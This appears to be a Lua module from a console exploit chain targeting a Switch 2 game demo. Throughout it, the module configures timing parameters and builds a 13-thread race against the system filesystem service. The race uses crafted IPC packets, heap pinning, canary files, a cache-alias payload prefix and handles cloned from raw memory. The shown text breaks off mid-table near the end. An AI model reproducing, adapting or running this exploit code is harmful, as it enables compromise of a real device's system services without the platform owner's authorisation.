-- s2_race.lua — Scratch Setup, 13-Worker Pthread Wave Engine, Canary Campaign & Cache Alias
-- Target: Switch 2 (Ounce) — Nora 2 Demo (Artemis Lua 5.1 VM)

local P  = require("s2_prim")
local FS = require("s2_fs")

local M = {}

local math_floor = math.floor
local math_ceil  = math.ceil
local math_min   = math.min
local math_max   = math.max
local math_abs   = math.abs
local str_byte   = string.byte
local str_char   = string.char
local str_sub    = string.sub
local str_rep    = string.rep
local str_format = string.format
local tbl_concat = table.concat

-- ---------------------------------------------------------------------------
-- 1. Configuration (Hybrid CivSwitchFS + Seedsow Hardware-Proven Parameters)
-- ---------------------------------------------------------------------------
function M.create_config(attempt_idx, opts)
    opts = opts or {}
    -- Phase 2.4: the shot loop holds the per-attempt schedule index on a hit or
    -- a held short (reference configAttempt) and passes the composed rung in
    -- opts.shot; without opts this is identical to the 2.3 behaviour.
    local config_attempt = math_floor(tonumber(opts.config_attempt) or tonumber(attempt_idx) or 1)
    if config_attempt < 1 then config_attempt = 1 end
    local base_buckets = {0x14A0000, 0x13B0000, 0x1450000, 0x1400000, 0x1360000}
    local requested_start = math_floor(tonumber(_G.S2_ALIAS_BUCKET_START) or 1)
    local start_idx = ((requested_start - 1 + (config_attempt - 1)) % #base_buckets) + 1
    local alias_offset = base_buckets[start_idx]
    local buckets = {alias_offset}
    for i = 1, #base_buckets do
        if base_buckets[i] ~= alias_offset then
            buckets[#buckets + 1] = base_buckets[i]
        end
    end
    local prefix_bytes = P.str_to_bytes(P.u64s(alias_offset) .. "AAAAAAAA\1\0")
    -- Phase 2.2 (CivSwitchFS 1.7.0 deterministic wave) — all default-off; the
    -- v1.1.0 engine only sees these fields when _G.S2_DET_WAVE == true.
    local det_wave = (_G.S2_DET_WAVE == true)
    local burst_schedule = {0, 1, 2, 3, 4, 5}
    local resolve_bp = nil
    local ok_aim, aim = pcall(require, "s2_aim")
    if ok_aim and type(aim) == "table" then
        if type(aim.BURST_PAGE_SCHEDULE) == "table" then burst_schedule = aim.BURST_PAGE_SCHEDULE end
        if type(aim.resolve_burst_pages) == "function" then resolve_bp = aim.resolve_burst_pages end
    end
    if type(_G.S2_BURST_PAGE_SCHEDULE) == "table" then
        burst_schedule = _G.S2_BURST_PAGE_SCHEDULE
    end
    if not resolve_bp then
        resolve_bp = function(schedule, attempt)
            if type(schedule) ~= "table" or #schedule == 0 then return 0 end
            local n = math_floor(tonumber(attempt) or 1)
            if n < 1 then n = 1 end
            local v = schedule[((n - 1) % #schedule) + 1]
            if type(v) == "number" and v > 0 and v == math_floor(v) and v < 2147483648 then
                return v
            end
            return 0
        end
    end
    local pin_prior = 7440
    if type(_G.S2_PIN_PRIOR_BYTES) == "number" and _G.S2_PIN_PRIOR_BYTES > 0 then
        pin_prior = _G.S2_PIN_PRIOR_BYTES
    end
    local pin_ref = _G.S2_PIN_COST_REFERENCE
    local pin_ref_valid = type(pin_ref) == "number" and pin_ref > 0
        and pin_ref == math_floor(pin_ref) and pin_ref <= 0x100000
    local det_pin_bytes, det_pin_locked = nil, false
    if det_wave then
        if pin_ref_valid then
            det_pin_bytes, det_pin_locked = pin_ref, true
        else
            det_pin_bytes, det_pin_locked = pin_prior, false
        end
    end
    local cfg = {
        SLOT_SIZE                  = 0x800,
        attemptIndex               = attempt_idx or 1,
        configAttempt              = config_attempt,
        SHOT_LOOP                  = opts.shot_loop == true,
        -- Keep Seedsow's original 0x180000 buffer allocation/footprint; only the
        -- hole request length is tuned on Nora 2 (HOLE_READ_SIZE).
        WAVE_READ_SIZE             = 0x180000,
        HOLE_READ_SIZE             = _G.S2_HOLE_READ_SIZE or 0xE0000,
        DIRTY_FILE_SIZE            = 0x700000,  -- 7 MiB dirty write (1 MiB under the BC save cap)
        MAX_CONTROL_WAVES          = _G.S2_MAX_CONTROL_WAVES or 13,
        MAX_COPY_ATTEMPTS          = 10,
        COPY_BATCHES               = 1,
        MAX_ADDRESS_CANDIDATES     = 5,
        MAX_POOL_REFINEMENT_READS  = 16,
        MAX_POOL_ANCHOR_CANDIDATES = 4,
        MAX_METADATA_ANCHOR_CHECKS = 16,
        MAX_METADATA_PAGE_PROBES   = 16,
        MAX_ROOT_LAYOUT_SCANS      = 4,
        CANARY_LENGTH              = 0x5A0,
        EXTENT_SIZE                = 0x2440,
        POSITIVE_FILL_SEGMENT      = 200,
        PINNING_ALLOCATION_BYTES   = det_pin_bytes, -- Dynamic on Wave 1 (v1.1.0); det wave: prior/locked reference
        HEAP_JITTER_BYTES          = 192,
        DET_WAVE                   = det_wave,
        DET_SHOT                   = false,
        -- Phase 2.5: regime gate (log-only, _G.S2_REGIME_GATE == true; default off)
        REGIME_GATE                = (_G.S2_REGIME_GATE == true),
        MAX_PIN_WAVES              = 5,
        PIN_FROZEN_WAVE_REPEATS    = 2,
        MAX_PLAUSIBLE_PIN_BYTES    = 0x100000,
        PIN_WORKER_ROLES           = {0, 6, 9},
        PIN_COST_PRIOR             = pin_prior,
        PINNING_COST_LOCKED        = det_pin_locked,
        PINNING_COST_CANDIDATE     = 0,
        BURST_PAGE_SCHEDULE        = burst_schedule,
        CLASS_PAGE_BURST_PAGES     = resolve_bp(burst_schedule, config_attempt),
        ALIAS_OFFSET               = alias_offset,
        ALIAS_BUCKETS              = buckets,
        MARKER_OFFSET              = 0x2340,    -- Dynamically scanned for "canary" in initial read
        WINDOW_MINIMUM_CACHE_HELD  = 0x2600,
        FIELD_MINIMUM_CACHE_HELD   = 0x2600,    -- Issue #3 fix for Seedsow Demo & Retail
        MONITORING_ROUNDS          = 4,
        CACHE_READ_SIZE            = 0x200000,  -- 2 MiB widened read
        CONTROL_SIZE               = 0x4000,    -- 16 KiB cache block
        ROOT_CAPTURE_SIZE          = 0x4D8000,
        ROOT_CAPTURE_BACK          = 0x500000,
        ROOT_CAPTURE_GAP           = 0x28000,
        ROOT_CAPTURE_CHUNK         = 0x28000,
        ROOT_CAPTURE_CHUNKS        = 31,
        CACHE_ALIAS_PREFIX         = prefix_bytes,
        triggerInitialDelayNs      = 2400000,
        FIRST_WAVE_SETTLE_MS       = _G.S2_FIRST_WAVE_SETTLE_MS or 500,
        roleDelays  = {0, 300000, 350000, 450000, 550000, 650000, 1700000, 2000000, 2150000, 2800000},
        guardDelays = {0, 150000},
        roleLabels  = {"commit", "bottleneck", "frag0", "frag1", "frag2", "frag3",
                       "canary", "filler0", "filler1", "release", "guard0", "guard1", "trigger"},
        throughRoles = {"commit", "frag0", "frag1", "frag2", "frag3"},
        heldRoles    = {"canary", "filler0", "filler1", "guard0", "guard1"},
        overlapRoles = {"commit", "frag0", "frag1", "frag2", "frag3",
                        "canary", "filler0", "filler1", "guard0", "guard1"},
    }
    -- Phase 2.3: deterministic shot composition (CivSwitchFS 1.7.0 planShotComposition
    -- + validateGuardPlan). Only active when _G.S2_DET_WAVE == true and s2_aim loaded;
    -- otherwise the 2.2 config above is used unchanged.
    if det_wave and ok_aim and type(aim) == "table"
            and type(aim.plan_aim_ladder) == "function"
            and type(aim.plan_shot_composition) == "function" then
        local ladder = aim.plan_aim_ladder()
        local start_rung = tonumber(aim.LADDER_START_RUNG) or 0
        local requested_rung = tonumber(_G.S2_SHOT_RUNG)
        if requested_rung ~= nil and requested_rung == math_floor(requested_rung) then
            start_rung = requested_rung
        end
        local rung, comp = nil, nil
        if type(opts.shot) == "table" and type(opts.shot.aim) == "number" then
            -- Phase 2.4 shot loop: the plan owns the rung (composed already).
            rung = {runPages = opts.shot.runPages, guardCount = opts.shot.guardCount,
                guardChunks = opts.shot.guardChunks, carvedPages = opts.shot.carvedPages,
                chunkIndex = opts.shot.chunkIndex, aim = opts.shot.aim}
            comp = {payloadBytes = opts.shot.payloadBytes, pieces = opts.shot.pieces,
                fragmentRoles = opts.shot.fragmentRoles, spareRoles = opts.shot.spareRoles or {},
                guardRoles = opts.shot.guardRoles}
            local sr = tonumber(opts.shot_rung)
            if sr ~= nil then start_rung = sr end
        elseif type(ladder) == "table" and #ladder > 0 then
            if start_rung < 0 then start_rung = 0 end
            if start_rung > #ladder - 1 then start_rung = #ladder - 1 end
            rung = ladder[start_rung + 1]
            comp = aim.plan_shot_composition({guardCount = rung.guardCount, aim = rung.aim})
        end
        if type(rung) == "table" and type(comp) == "table" then
            do
                local labels = cfg.roleLabels
                local worker_roles = {0, 1}
                for _, r in ipairs(comp.fragmentRoles) do worker_roles[#worker_roles + 1] = r end
                -- SPARE_PATH_ROLES stays empty for a shot (reference config.mjs:1082):
                -- freed path slots only launch when borrowed as rename guards.
                worker_roles[#worker_roles + 1] = 6
                worker_roles[#worker_roles + 1] = 9
                for _, r in ipairs(comp.guardRoles) do worker_roles[#worker_roles + 1] = r end
                worker_roles[#worker_roles + 1] = 12
                local base_delays = (type(aim.SHOT_PLAN_GUARD_DELAYS) == "table")
                    and aim.SHOT_PLAN_GUARD_DELAYS
                    or {100000, 150000, 200000, 250000, 300000, 350000, 400000}
                local delays = {}
                for k = 1, #comp.guardRoles do
                    if base_delays[k] then
                        delays[k] = base_delays[k]
                    else
                        delays[k] = base_delays[#base_delays] + (k - #base_delays) * 50000
                    end
                end
                local vg
                if type(aim.validate_guard_plan) == "function" then
                    vg = aim.validate_guard_plan({guardRoles = comp.guardRoles, guardDelays = delays,
                        workerRoles = worker_roles, candidateReadInWave = false,
                        candidateReadRole = 7, fragmentRoles = comp.fragmentRoles})
                else
                    vg = {ok = true}
                end
                if type(vg) == "table" and vg.ok then
                    local through, held, overlap, protected_roles, worker_ids = {}, {}, {}, {}, {}
                    for _, r in ipairs(worker_roles) do
                        if r ~= 1 and r ~= 9 and r ~= 12 then
                            protected_roles[#protected_roles + 1] = r
                        end
                    end
                    through[#through + 1] = labels[1]          -- commit
                    for _, r in ipairs(comp.fragmentRoles) do through[#through + 1] = labels[r + 1] end
                    held[#held + 1] = labels[7]                -- canary
                    for _, r in ipairs(comp.guardRoles) do held[#held + 1] = labels[r + 1] end
                    for i = 1, #through do overlap[#overlap + 1] = through[i] end
                    for i = 1, #held do overlap[#overlap + 1] = held[i] end
                    for k = 1, #worker_roles do worker_ids[k] = worker_roles[k] + 1 end
                    cfg.DET_SHOT = true
                    cfg.SHOT_RUNG = start_rung
                    cfg.SHOT = {rung = rung, composition = comp, ladder = ladder}
                    cfg.MARKER_OFFSET = rung.aim
                    cfg.PAYLOAD_BYTES = comp.payloadBytes
                    cfg.FRAGMENT_ROLES = comp.fragmentRoles
                    cfg.SPARE_PATH_ROLES = {}
                    cfg.GUARD_ROLES = comp.guardRoles
                    cfg.guardDelays = delays
                    cfg.workerRoles = worker_roles
                    cfg.WORKER_IDS = worker_ids
                    cfg.throughRoles = through
                    cfg.heldRoles = held
                    cfg.overlapRoles = overlap
                    cfg.PROTECTED_ROLES = protected_roles
                    cfg.ALIAS_READBACK_SLOTS = 2
                    cfg.WINDOW_MINIMUM_CACHE_HELD = 0x600
                    cfg.FIELD_MINIMUM_CACHE_HELD = 0x600
                    cfg.EXPECTED_COPY_TRIGGER = 0x2eec02
                    cfg.MAX_COPY_WAVES_PER_STEP = 3
                    if _G.S2_MAX_COPY_WAVES_PER_STEP ~= nil then
                        local ov = math_floor(tonumber(_G.S2_MAX_COPY_WAVES_PER_STEP) or 0)
                        if ov >= 1 and ov <= 20 then cfg.MAX_COPY_WAVES_PER_STEP = ov end
                    end
                end
            end
        end
    end
    return cfg
end

function M.set_alias_offset(config, new_offset)
    config.ALIAS_OFFSET = new_offset
    config.CACHE_ALIAS_PREFIX = P.str_to_bytes(P.u64s(new_offset) .. "AAAAAAAA\1\0")
end

function M.log_attempt_summary(config, hit, elapsed_ms, log_fn)
    if not log_fn then return end
    log_fn(str_format("RACE[#%d]: profile=0x%x alias=0x%x %s (%dms)",
        config.attemptIndex or 1,
        config.HOLE_READ_SIZE or config.WAVE_READ_SIZE or 0x10000,
        config.ALIAS_OFFSET or 0,
        hit and "HIT" or "MISS",
        math_floor((elapsed_ms or 0) + 0.5)))
end

-- ---------------------------------------------------------------------------
-- 2. Setup Steps (S1–S10): Sessions, Leftover Cleanup, Scratch Tree & Frames
-- ---------------------------------------------------------------------------
function M.cleanup_leftover_scratch(fs, saved_handle, log_fn, scan_ns2_gap)
    local removed = {}
    -- 0. Remove any s2_run.log from save:/ so root directory layout matches reference
    local log_entry = fs.ipc_get_entry_type(saved_handle, "/s2_run.log")
    if log_entry.transport == 0 and log_entry.result == 0 then
        fs.ipc_delete_file(saved_handle, "/s2_run.log")
        removed[#removed + 1] = "/s2_run.log"
    end
    -- 1. Check /hole (single GetEntryType, zero directory allocation when absent)
    local hole_entry = fs.ipc_get_entry_type(saved_handle, "/hole")
    if hole_entry.transport == 0 and hole_entry.result == 0 then
        fs.ipc_file_invalidate(saved_handle, "/hole/commit_data", 0x800000)
        fs.ipc_file_invalidate(saved_handle, "/hole/big8", 0x800000)
        fs.remove_scratch_tree(saved_handle, "/hole")
        removed[#removed + 1] = "/hole"
    end
    -- 2. Only list "/" for leftover /NS2_GAP_* when save space is low (commit 0b188bd:
    -- opening IDirectory before the wave perturbs the fsp-srv heap)
    if scan_ns2_gap then
        local root_list = fs.ipc_list_directory(saved_handle, "/", 3)
        for _, entry in ipairs(root_list.entries or {}) do
            if entry.type == 0 and str_sub(entry.name, 1, 8) == "NS2_GAP_" then
                local dir_path = "/" .. entry.name
                fs.ipc_file_invalidate(saved_handle, dir_path .. "/commit_data", 0x1000000)
                fs.remove_scratch_tree(saved_handle, dir_path)
                removed[#removed + 1] = dir_path
            end
        end
    end
    if #removed > 0 then
        fs.ipc_commit(saved_handle)
        if log_fn then
            log_fn("SETUP: cleaned leftover scratch: " .. tbl_concat(removed, ", "))
        end
    end
    return removed
end

function M.setup_attempt(rt, fs, config, log_fn)
    local function log(msg) if log_fn then log_fn(msg) end end

    local root_session = fs.open_fsp_session()
    if root_session == 0 then
        return {ok = false, failureReason = "fsp-session-open-failed"}
    end
    -- Pin and hole both touch the process data storage.  Use a separate
    -- fsp-srv session for the pin so it does not queue behind the hole read's
    -- per-filesystem lock (the same fix used by the later Jinkies port).
    local pin_session = root_session
    if _G.S2_USE_PIN_SESSION ~= false then
        pin_session = fs.open_fsp_session()
    end
    if pin_session == 0 then
        rt.close_handle(root_session)
        return {ok = false, failureReason = "pin-fsp-session-open-failed"}
    end
    local function close_sessions()
        if pin_session ~= 0 and pin_session ~= root_session then
            rt.close_handle(pin_session)
        end
        if root_session ~= 0 then
            rt.close_handle(root_session)
        end
    end

    local pkt_buf = rt.alloc_page(0x2000)
    -- Nora 2: locate the real save IFileSystem domain proxy through the mount's
    -- FileSystemServiceObjectAdapter:
    --   accessor+0x28 -> impl; impl+0x08 -> CmifProxy<IFileSystem>;
    --   proxy+0x10 -> session manager; proxy+0x18 -> remote objectId.
    -- The manager's pool head at +0x40 points to a node whose first u32 is a
    -- valid borrowed fsp-srv domain-session handle.
    local D = require("fsdirect")
    local save_mount = D.find_mount(nil, nil, "save")
    if not save_mount then
        close_sessions()
        return {ok = false, failureReason = "save-mount-unavailable"}
    end
    local function save_domain_info(mount)
        if not mount or not mount.accessor or mount.accessor == 0 then return nil end
        local ab = rt.safe_read(mount.accessor, 0x30)
        local impl = ab and P.u64(ab, 0x28) or 0
        local ib = rt.safe_read(impl, 0x10)
        local inner = ib and P.u64(ib, 0x08) or 0
        local nb = rt.safe_read(inner, 0x20)
        local mgr = nb and P.u64(nb, 0x10) or 0
        local obj = nb and P.u32(nb, 0x18) or 0
        local mb = rt.safe_read(mgr, 0x50)
        local head = mb and P.u64(mb, 0x40) or 0
        local hb = rt.safe_read(head, 4)
        local borrowed = hb and P.u32(hb, 0) or 0
        if obj == 0 or borrowed == 0 or borrowed >= 0xffff8000 then return nil end
        return {manager = mgr, objectId = obj, borrowed = borrowed}
    end
    local save_domain = save_domain_info(save_mount)
    if not save_domain then
        close_sessions()
        return {ok = false, failureReason = "save-domain-unavailable"}
    end
    local saved_handle = fs.clone_object(save_domain.borrowed, save_domain.objectId)
    local temporary_handle = (saved_handle ~= 0)
        and fs.clone_object(save_domain.borrowed, save_domain.objectId) or 0
    if saved_handle == 0 or temporary_handle == 0 then
        if saved_handle ~= 0 then rt.close_handle(saved_handle) end
        if temporary_handle ~= 0 then rt.close_handle(temporary_handle) end
        close_sessions()
        return {ok = false, failureReason = "save-filesystem-clone-failed"}
    end

    -- Clean any leftover /hole or /NS2_GAP_* from an interrupted prior run
    local removed_scratch = M.cleanup_leftover_scratch(fs, saved_handle, log_fn)
    if removed_scratch and #removed_scratch > 0 then
        rt.wait_ms(300)
    end

    -- Phase 2.5 (_G.S2_REGIME_GATE): reference heap baseline (cmd 1009) right after
    -- the sessions are open and before the scratch tree exists (reference
    -- ctx.heapBaseline / logHeapBaseline). Log-only observation for the REGIME: line.
    local heap_baseline = nil
    if config.REGIME_GATE == true then
        heap_baseline = fs.read_allocation_counters(root_session, pkt_buf)
        local ok_aim_base, aim_base = pcall(require, "s2_aim")
        if ok_aim_base and type(aim_base) == "table"
                and type(aim_base.format_heap_baseline_line) == "function"
                and type(aim_base.regime_vector_from_1based) == "function" then
            log(aim_base.format_heap_baseline_line(
                aim_base.regime_vector_from_1based(heap_baseline)))
        end
    end

    local SCRATCH_DIR     = "/hole"
    local dirty_file_path = SCRATCH_DIR .. "/commit_data"
    local canary_path     = FS.normalized_path(SCRATCH_DIR .. "/canary", config.CANARY_LENGTH)
    local selected_dir    = SCRATCH_DIR .. "/selected"
    local salt            = tostring(math_floor(rt.get_tick() % 1000000000))
    local segments        = {"S0_" .. salt, "S1_" .. salt, "S2_" .. salt}
    local marker_path     = SCRATCH_DIR .. "/" .. segments[1] .. "/" .. segments[2] .. "/" .. segments[3] .. "/SPAN_MARKER"

    local storage_handle, trigger_handle, extent_trigger_handle, aux_storage_handle = 0, 0, 0, 0
    local save_clones, root_clones = {}, {}
    local function fail_setup(reason, has_scratch)
        if has_scratch then
            fs.ipc_file_invalidate(saved_handle, dirty_file_path, config.DIRTY_FILE_SIZE)
            fs.remove_scratch_tree(saved_handle, SCRATCH_DIR)
        end
        for _, h in ipairs(save_clones) do rt.close_handle(h) end
        for _, h in ipairs(root_clones) do rt.close_handle(h) end
        rt.close_handle(trigger_handle)
        rt.close_handle(extent_trigger_handle)
        rt.close_handle(aux_storage_handle)
        rt.close_handle(storage_handle)
        rt.close_handle(saved_handle)
        rt.close_handle(temporary_handle)
        close_sessions()
        return {ok = false, failureReason = reason}
    end

    local space_before = fs.ipc_free_space(saved_handle, "/")
    if space_before.error ~= 0 or space_before.bytes <= (config.DIRTY_FILE_SIZE + 0x410000) then
        M.cleanup_leftover_scratch(fs, saved_handle, log_fn, true)
        space_before = fs.ipc_free_space(saved_handle, "/")
        if space_before.error ~= 0 or space_before.bytes <= (config.DIRTY_FILE_SIZE + 0x410000) then
            return fail_setup("insufficient-save-free-space", false)
        end
    end

    if fs.ipc_create_directory(saved_handle, SCRATCH_DIR) ~= 0 or fs.ipc_commit(saved_handle) ~= 0 then
        return fail_setup("scratch-root-create-failed", true)
    end

    if fs.ipc_create_file(saved_handle, dirty_file_path, config.DIRTY_FILE_SIZE) ~= 0 then
        return fail_setup("dirty-file-create-failed", true)
    end

    -- Create nested canary parent directories + 1-byte canary file
    local parts = {}
    for seg in canary_path:sub(2):gmatch("[^/]+") do
        parts[#parts + 1] = seg
    end
    for i = 2, #parts - 1 do
        local sub_dir = "/" .. tbl_concat(parts, "/", 1, i)
        local rc = fs.ipc_create_directory(saved_handle, sub_dir)
        if rc ~= 0 and (rc % 0x400000) ~= 0x402 then
            return fail_setup("canary-mkdir-failed", true)
        end
    end
    if fs.ipc_create_file(saved_handle, canary_path, 1) ~= 0 then
        return fail_setup("canary-file-create-failed", true)
    end

    -- Measure empty-path abort control result
    local abort_ctrl = fs.ipc_get_entry_type(saved_handle, "", 1)
    local abort_control_canonical = (abort_ctrl.result or 0x202) % 0x400000

    if fs.ipc_create_directory(saved_handle, selected_dir) ~= 0 then
        return fail_setup("selected-dir-create-failed", true)
    end

    local running = SCRATCH_DIR
    for i = 1, #segments do
        running = running .. "/" .. segments[i]
        if fs.ipc_create_directory(temporary_handle, running) ~= 0 then
            return fail_setup("span-dir-create-failed", true)
        end
    end
    if fs.ipc_create_file(temporary_handle, marker_path, 1) ~= 0 then
        return fail_setup("span-marker-create-failed", true)
    end

    -- Commit the scratch tree before any wave: its metadata must not still be dirty when a
    -- wave writes DIRTY_FILE_SIZE bytes, or both together can pass the ~8 MiB save cap.
    local tree_commit, tree_tx = fs.ipc_commit(saved_handle)
    if tree_commit ~= 0 or tree_tx ~= 0 then
        return fail_setup("scratch-tree-commit-failed", true)
    end

    -- Open primary IStorage + clones
    local storage_before = fs.read_allocation_counters(root_session, pkt_buf)
    storage_handle = fs.open_content_storage(root_session)
    local storage_after  = fs.read_allocation_counters(root_session, pkt_buf)
    if storage_handle == 0 then
        return fail_setup("primary-storage-open-failed", true)
    end
    local storage_open_cost = (storage_before and storage_after) and (storage_before[6] - storage_after[6]) or nil
    if storage_open_cost and storage_open_cost >= 0x400 and storage_open_cost <= 0x40000 then
        config.MEASURED_STORAGE_COST = storage_open_cost
    end

    local sz_info = fs.ipc_storage_get_size(storage_handle)
    config.STORAGE_SIZE = sz_info.size
    -- Do NOT read from storage_handle before Wave 1 (commit 0b188bd &CivSwitchFS setup.mjs):
    -- pre-wave storage reads warm the cache block and perturb the fsp-srv heap, stopping the canary flip.
    if _G.S2_MARKER_OFFSET and not config.DET_SHOT then
        config.MARKER_OFFSET = _G.S2_MARKER_OFFSET
    end

    for i = 1, 6 do
        local h = fs.clone_fs_session(saved_handle)
        if h == 0 then return fail_setup("save-clone-failed-" .. i, true) end
        save_clones[i] = h
    end
    for i = 1, 4 do
        local h = fs.clone_fs_session(root_session)
        if h == 0 then return fail_setup("root-clone-failed-" .. i, true) end
        root_clones[i] = h
    end
    trigger_handle        = fs.clone_fs_session(saved_handle)
    extent_trigger_handle = fs.clone_fs_session(temporary_handle)
    aux_storage_handle    = fs.open_content_storage(root_session)
    if trigger_handle == 0 or extent_trigger_handle == 0 or aux_storage_handle == 0 then
        return fail_setup("trigger-or-aux-open-failed", true)
    end

    -- Allocate packet & path buffers
    local extent_total  = config.EXTENT_SIZE + 1
    -- Keep separate rt.alloc_page() allocations here: this is the layout
    -- used by the Nora 2 boot that reached alias step 6/7 successfully.
    -- A contiguous 0x2000-stride arena was tested and did not reduce crashes.
    local trigger_buf   = rt.alloc_page(0x2000)
    local fragment_bufs = {}
    for i = 1, 4 do fragment_bufs[i] = rt.alloc_page(0x2000) end

    local canary_buf_mem = rt.alloc_page(0x1000)
    rt.wr_str(canary_buf_mem, canary_path)

    local guard_path   = FS.normalized_path(SCRATCH_DIR .. "/absent", 0x300)
    local guard_path_c = str_sub(guard_path, 1, #guard_path - 1) .. "C"
    local guard_buf0   = rt.alloc_page(0x1000)
    local guard_buf1   = rt.alloc_page(0x1000)
    rt.wr_str(guard_buf0, guard_path)
    rt.wr_str(guard_buf1, guard_path_c)
    local canary_out = rt.alloc_page(0x1000, false)
    local trigger_out = rt.alloc_page(0x1000, false)

    local filler_src  = "/NS2_SRC00000000"
    local filler_dst  = FS.normalized_path(SCRATCH_DIR .. "/page_absent", 0x7EF)
    local filler_buf0 = rt.alloc_page(0x1000)
    local filler_buf1 = rt.alloc_page(0x1000)
    rt.wr_str(filler_buf0, filler_src)
    rt.wr_str(filler_buf1, filler_dst)

    -- Path-pair control check (RenameFile cmd 5 must return 0x202)
    local fc_rc, fc_tx = fs.ipc_rename_file(saved_handle, filler_src, filler_dst, 16, 0x7F0)
    local gc_rc, gc_tx = fs.ipc_rename_file(saved_handle, guard_path, guard_path_c, 0x301, 0x301)
    if fc_tx ~= 0 or (fc_rc % 0x400000) ~= 0x202 or gc_tx ~= 0 or (gc_rc % 0x400000) ~= 0x202 then
        return fail_setup("path-pair-control-failed", true)
    end

    -- Build 13 request packet pages (REQ[1..13] for roles 0..12)
    local REQ = {}
    for i = 1, 13 do REQ[i] = rt.alloc_page(0x2000) end
    local bottleneck_recv = rt.alloc_page(config.WAVE_READ_SIZE + 0x2000)
    local hole_read_size = config.HOLE_READ_SIZE or config.WAVE_READ_SIZE

    local req_strs = {}
    -- Role 0 (REQ[1]): Commit (cmd 10, ctx 3)
    req_strs[1] = P.apply_context(P.packet(10, ""), 3)
    -- Role 1 (REQ[2]): IStorage::Read (cmd 0, B descriptor, ctx 9)
    req_strs[2] = P.apply_context(P.packet(0, P.u64s(0) .. P.u64s(hole_read_size), {
        b = {{addr = bottleneck_recv, size = hole_read_size, mode = 1}}
    }), 9)
    -- Roles 2..5 (REQ[3..6]): fragment cmd 1002, ctx 3
    for i = 1, 4 do
        req_strs[2 + i] = P.apply_context(P.packet(1002, "", {
            x = {{addr = fragment_bufs[i], size = config.SLOT_SIZE}}
        }), 3)
    end
    -- Role 6 (REQ[7]): canary GetEntryType (cmd 7, ctx 9)
    req_strs[7] = P.apply_context(P.packet(7, "", {
        x = {{addr = canary_buf_mem, size = #canary_path + 1}}
    }), 9)
    -- Roles 7..8 (REQ[8..9]): filler RenameFile (cmd 5, ctx 9); Phase 2.3 shot:
    -- rename slots listed in GUARD_ROLES carry the guard rename packet instead.
    local guard_role_set = {}
    if config.DET_SHOT == true and type(config.GUARD_ROLES) == "table" then
        for _, r in ipairs(config.GUARD_ROLES) do guard_role_set[r] = true end
    end
    local function guard_rename_packet()
        return P.apply_context(P.packet(5, "", {
            x = {
                {addr = guard_buf0, size = 0x301, index = 0},
                {addr = guard_buf1, size = 0x301, index = 1}
            }
        }), 9)
    end
    for idx = 8, 9 do
        if guard_role_set[idx - 1] then
            req_strs[idx] = guard_rename_packet()
        else
            req_strs[idx] = P.apply_context(P.packet(5, "", {
                x = {
                    {addr = filler_buf0, size = 16, index = 0},
                    {addr = filler_buf1, size = 0x7F0, index = 1}
                }
            }), 9)
        end
    end
    -- Role 9 (REQ[10]): CloseObject (domain close)
    req_strs[10] = P.domain_close_object(1)
    -- Roles 10..11 (REQ[11..12]): guard RenameFile (cmd 5, ctx 9)
    for idx = 11, 12 do
        req_strs[idx] = guard_rename_packet()
    end
    -- Role 12 (REQ[13]): trigger GetEntryType (cmd 7, ctx 9)
    req_strs[13] = P.apply_context(P.packet(7, "", {
        x = {{addr = trigger_buf, size = config.SLOT_SIZE}}
    }), 9)

    -- v1.3.3-opt: pad request packets to the full 0x200 reset window once,
    -- so reset_wave_state can rewrite them with a single wr per packet
    -- instead of memset+wr (13 fewer call_deep per wave step).  The padded
    -- bytes are zeros, identical to what the memset produced.
    for i = 1, 13 do
        if #req_strs[i] < 0x200 then
            req_strs[i] = req_strs[i] .. string.rep("\0", 0x200 - #req_strs[i])
        end
    end
    for i = 1, 13 do rt.wr(REQ[i], req_strs[i]) end

    local pin_pkt   = rt.alloc_page(0x2000)
    local clear_pkt = rt.alloc_page(0x2000)
    local pre_pkt   = rt.alloc_page(0x2000)
    local pin_str_200  = P.apply_context(P.packet(200, ""), 9)
    local pin_str_1009 = P.apply_context(P.packet(1009, ""), 9)
    if #pin_str_1009 < 0x200 then
        pin_str_1009 = pin_str_1009 .. string.rep("\0", 0x200 - #pin_str_1009)
    end
    rt.wr(pin_pkt, pin_str_200)
    rt.wr(clear_pkt, pin_str_1009)
    rt.wr(pre_pkt, pin_str_1009)

    -- Gate & synchronization block
    local gate_block = rt.alloc_page(0x4000)
    local gates = {
        block              = gate_block,
        masterGate         = gate_block + 0x000,
        bottleneckDoneGate = gate_block + 0x100,
        groupReleasedGate  = gate_block + 0x200,
        guardLaunchedGate  = gate_block + 0x300,
        bottleneckFinished = gate_block + 0x400,
        completedFlag      = gate_block + 0x500,
        earlyHole          = gate_block + 0x600,
        sampledCompleted   = gate_block + 0x700,
        sampledEarlyHole   = gate_block + 0x800,
        zeroByte           = gate_block + 0x900,
        spacingDecision    = gate_block + 0xA00,
        spacingPreset      = gate_block + 0xA10,
        roleDoneFlags      = gate_block + 0xB00,
        groupSessionSlot   = gate_block + 0xC00,
        triggerHandleSlot  = gate_block + 0xC08,
        pthreadSlots       = gate_block + 0x1000, -- 13 * 16 bytes
    }
    local save_role_paths = {
        canary_path = canary_buf_mem,
        canary_out  = canary_out,
        filler_old  = filler_buf0,
        filler_new  = filler_buf1,
        guard_old   = guard_buf0,
        guard_new   = guard_buf1,
        trigger_path = trigger_buf,
        trigger_out  = trigger_out,
    }

    -- Build 13 worker plans & frames
    local wave_data = M.build_wave_infrastructure(rt, config, REQ, pin_pkt, clear_pkt, pre_pkt,
        save_mount, save_role_paths, save_clones, root_clones, storage_handle, root_session,
        trigger_buf, gates, pin_session)

    log("SETUP: scratch tree & 13 pthread workers ready")
    return {
        ok                    = true,
        FIRST_WAVE_SETTLE_MS  = config.FIRST_WAVE_SETTLE_MS,
        heapBaseline          = heap_baseline,
        pktBuf                = pkt_buf,
        SCRATCH_DIR           = SCRATCH_DIR,
        dirtyFilePath         = dirty_file_path,
        canaryPath            = canary_path,
        selectedDir           = selected_dir,
        segments              = segments,
        abortControlCanonical = abort_control_canonical,
        extentTotal           = extent_total,
        triggerBuf            = trigger_buf,
        fragmentBufs          = fragment_bufs,
        REQ                   = REQ,
        reqStrs               = req_strs,
        pinPkt                = pin_pkt,
        clearPkt              = clear_pkt,
        prePkt                = pre_pkt,
        pinStr200             = pin_str_200,
        pinStr1009            = pin_str_1009,
        gates                 = gates,
        saveRolePaths         = save_role_paths,
        waveData              = wave_data,
        handles = {
            rootSession            = root_session,
            pinSession             = pin_session,
            pinSessionIndependent  = (pin_session ~= root_session),
            savedHandle            = saved_handle,
            temporaryHandle        = temporary_handle,
            storageHandle          = storage_handle,
            auxiliaryStorageHandle = aux_storage_handle,
